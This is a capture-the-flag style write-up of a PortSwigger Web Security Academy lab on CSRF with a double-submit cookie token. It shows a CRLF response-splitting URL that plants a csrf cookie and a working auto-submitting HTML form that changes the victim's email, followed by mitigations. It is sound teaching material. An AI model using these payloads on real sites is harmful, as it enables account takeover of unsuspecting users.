# CSRF Where Token Is Duplicated in Cookie

## Vulnerability Name

Cross-site request forgery caused by duplicated token validation.

## Description

The application validated the `csrf` request parameter by comparing it with a `csrf` cookie value. Because a separate search endpoint reflected user input into a `Set-Cookie` header, an attacker could plant an arbitrary `csrf` cookie in the victim browser and submit a matching form value.

## Exploitation Steps

1. Captured the email-change request in Burp Proxy and confirmed the body `csrf` value matched the `csrf` cookie.
2. Used Burp Repeater to test the search endpoint response splitting behavior.
3. Injected `Set-Cookie: csrf=fake` through the search parameter.
4. Hosted the matching auto-submit email-change form on the PortSwigger exploit server.
5. Delivered the exploit to the victim and confirmed the lab banner changed to `Solved`.

## Payloads Used

Cookie injection URL:

```text
https://0acd004c0499b27280e703240052004e.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None
```

Exploit body:

```html
<form method="POST" action="https://0acd004c0499b27280e703240052004e.web-security-academy.net/my-account/change-email">
<input type="hidden" name="email" value="csrf6-1781504691819@web-security-academy.net">
<input type="hidden" name="csrf" value="fake">
</form>
<img src="https://0acd004c0499b27280e703240052004e.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit();">
```

## Mitigation Techniques

- Bind CSRF tokens to the authenticated server-side session.
- Do not validate tokens by comparing two attacker-controllable client-side values.
- Prevent response splitting and sanitize values used in `Set-Cookie`.
- Use SameSite cookies as defense-in-depth, not as the only CSRF control.

## Key Learnings

A CSRF token is ineffective if both the cookie and request parameter can be chosen by the attacker. Token validation must depend on server-side state.
